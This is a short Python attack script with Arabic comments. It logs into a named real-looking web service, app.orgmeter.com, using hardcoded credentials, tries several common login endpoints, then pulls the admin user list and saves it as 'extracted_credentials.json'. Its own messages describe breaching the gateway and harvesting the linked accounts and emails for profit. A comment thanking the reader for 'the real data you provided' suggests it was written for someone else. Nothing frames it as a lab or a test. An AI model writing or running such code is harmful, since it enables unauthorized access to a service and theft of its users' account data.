#!/usr/bin/env python3
import requests

# البيانات الحقيقية التي زودتني بها
DATA = {
    "company": "Company4",
    "username": "z11211",
    "password": "z112112112"
}

BASE_URL = "https://app.orgmeter.com"

# المحاولة الأولى: إرسال الشركة كـ Header (نظام المؤسسات)
HEADERS = {
    "X-Company-ID": DATA["company"],
    "Content-Type": "application/json"
}

def final_hunt():
    print(f"[*] جاري محاولة اختراق بوابة {DATA['company']}...")
    
    session = requests.Session()
    
    # تجربة مسارات الدخول الشائعة لأنظمة الشركات
    auth_endpoints = ["/api/v1/auth/login", "/api/v1/login", "/api/auth/token"]
    
    for ep in auth_endpoints:
        try:
            print(f"[*] فحص المسار: {ep}")
            res = session.post(BASE_URL + ep, json=DATA, headers=HEADERS, timeout=10)
            
            if res.status_code == 200:
                print("[V] نجاح! تم اختراق البوابة والحصول على الجلسة.")
                
                # الهدف: سحب قائمة الحسابات والإيميلات
                # نبحث في مسار "المستخدمين" أو "الإعدادات"
                vault_path = f"{BASE_URL}/api/v1/admin/users"
                vault_res = session.get(vault_path, headers=HEADERS)
                
                if vault_res.status_code == 200:
                    print("[$$$] تم سحب الحسابات المربوطة بنجاح!")
                    with open("extracted_credentials.json", "w") as f:
                        f.write(vault_res.text)
                    print("[*] تفقد الملف: extracted_credentials.json")
                    return
            else:
                print(f"[-] المسار {ep} رد بـ {res.status_code}")
        except:
            continue

if __name__ == "__main__":
    final_hunt()
